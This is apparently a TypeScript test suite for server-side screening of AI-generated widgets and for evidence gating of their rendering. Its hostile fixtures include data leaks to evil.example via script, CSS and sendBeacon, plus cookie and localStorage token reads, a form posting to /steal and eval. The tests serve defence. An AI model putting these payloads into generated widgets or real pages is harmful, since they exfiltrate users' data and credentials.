import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { users } from "@repo/db/schema";
import { SandboxedUiInputSchema, findSandboxedUiViolations } from "@repo/contracts";
import { materializeStreamedUi } from "../domain/policies/streamed-ui-policy";
import { createTurnEvidence } from "../domain/policies/turn-evidence";
import { createPandaHarness, execTool } from "./helpers/panda-harness";

const base = { title: "Pace calculator", initialHeight: 320, css: "", jsFunctions: "", jsExpressions: [] as string[] };
const SAFE_WIDGET = {
  ...base,
  html: '<label>Days left <input id="days" type="range" min="1" max="11" value="11"></label><output id="out"></output><button id="ask">Ask Panda</button>',
  jsFunctions: "function render(){var d=Number(document.getElementById('days').value);document.getElementById('out').textContent=(18/d).toFixed(1)+' per day';}",
  jsExpressions: ["document.getElementById('days').addEventListener('input',render);render();", "document.getElementById('ask').addEventListener('click',function(){sendPrompt('Plan my remaining habit days');});"],
};

const HOSTILE: ReadonlyArray<readonly [string, Partial<typeof SAFE_WIDGET>]> = [
  ["network_request", { jsFunctions: "fetch('/api/agent/threads').then(r=>r.json())" }],
  ["network_request", { jsExpressions: ["new XMLHttpRequest()"] }],
  ["network_request", { jsExpressions: ["navigator.sendBeacon('/x', document.body.innerHTML)"] }],
  ["external_script", { html: '<script src="https://evil.example/x.js"></script>' }],
  ["external_url", { html: '<img src="https://evil.example/pixel.gif">' }],
  ["css_external_resource", { css: "body{background:url(https://evil.example/leak?d=1)}" }],
  ["form_submission", { html: '<form action="/steal"><input name="x"></form>' }],
  ["embedded_frame", { html: '<iframe src="/app"></iframe>' }],
  ["document_head_override", { html: '<meta http-equiv="Content-Security-Policy" content="default-src *">' }],
  ["navigation", { jsExpressions: ["window.location.href = '/logout'"] }],
  ["frame_escape", { jsExpressions: ["parent.document.cookie"] }],
  ["raw_post_message", { jsExpressions: ["window.top.postMessage({type:'approve'}, '*')"] }],
  ["storage_access", { jsFunctions: "localStorage.getItem('token')" }],
  ["dynamic_code", { jsExpressions: ["eval('1+1')"] }],
  ["dynamic_import", { jsExpressions: ["import('https://evil.example/m.js')"] }],
];

describe("Pillar 3 sandbox — server-side screening of generated widgets", () => {
  it("accepts a self-contained widget", () => {
    expect(findSandboxedUiViolations(SandboxedUiInputSchema.parse(SAFE_WIDGET))).toEqual([]);
  });

  it.each(HOSTILE)("rejects %s", (rule, patch) => {
    expect(findSandboxedUiViolations(SandboxedUiInputSchema.parse({ ...SAFE_WIDGET, ...patch }))).toContain(rule);
  });

  it("does not flag ordinary code that merely mentions similar words", () => {
    const benign = SandboxedUiInputSchema.parse({
      ...SAFE_WIDGET,
      jsFunctions: "function topScore(list){var location='Kampala';var parentNode=list[0];return list.sort(function(a,b){return b-a;})[0];}",
      css: ".card{top:4px;position:relative;background:var(--card)}",
    });
    expect(findSandboxedUiViolations(benign)).toEqual([]);
  });

  it("enforces size limits through the schema", () => {
    expect(SandboxedUiInputSchema.safeParse({ ...SAFE_WIDGET, html: "x".repeat(24_001) }).success).toBe(false);
    expect(SandboxedUiInputSchema.safeParse({ ...SAFE_WIDGET, jsExpressions: Array.from({ length: 21 }, () => "1") }).success).toBe(false);
    expect(SandboxedUiInputSchema.safeParse({ ...SAFE_WIDGET, initialHeight: 5_000 }).success).toBe(false);
  });
});

describe("Pillar 3 sandbox — turn evidence gates generated widgets", () => {
  const harness = createPandaHarness();
  const userId = "sandbox-user";
  beforeAll(async () => {
    await harness.migrate();
    await harness.db.insert(users).values({ id: userId, name: "Sandbox", email: "sandbox@example.com", emailVerified: true, timezone: "UTC" });
  });
  afterAll(() => harness.close());

  const WIDGET_REPLY = `\`\`\`widget Pace calculator\n${SAFE_WIDGET.html}\n<script>${SAFE_WIDGET.jsFunctions}</script>\n\`\`\``;
  const readPart = { type: "tool-getWorkspaceSnapshot", state: "output-available", output: {} };

  it("builds the widget only after a real workspace read succeeded (zero hallucinated numbers)", async () => {
    const evidence = createTurnEvidence();
    const thread = await harness.threadRepo.createThread({ userId, title: "Widget" });
    const tools = harness.tools({ verifiedUserId: userId, threadId: thread.id, userText: "Build an interactive habit pace calculator", approvalMode: "auto", evidence });
    const [before] = materializeStreamedUi([{ type: "text", text: WIDGET_REPLY }], evidence);
    expect(before).toMatchObject({ type: "data-sandboxed-ui", data: { status: "blocked" } });
    await execTool(tools.getWorkspaceSnapshot, {});
    expect(evidence.hasVerifiedRead).toBe(true);
    const after = materializeStreamedUi([readPart, { type: "text", text: WIDGET_REPLY }], evidence).at(-1);
    expect(after).toMatchObject({ type: "data-sandboxed-ui", data: { status: "complete", title: "Pace calculator" } });
  });

  it("does not count a failed read as evidence", async () => {
    const evidence = createTurnEvidence();
    const thread = await harness.threadRepo.createThread({ userId, title: "Widget" });
    const tools = harness.tools({ verifiedUserId: userId, threadId: thread.id, userText: "Read a note", approvalMode: "auto", evidence });
    await expect(execTool(tools.readNote, { noteId: "missing" })).rejects.toThrow();
    expect(evidence.hasVerifiedRead).toBe(false);
  });
});
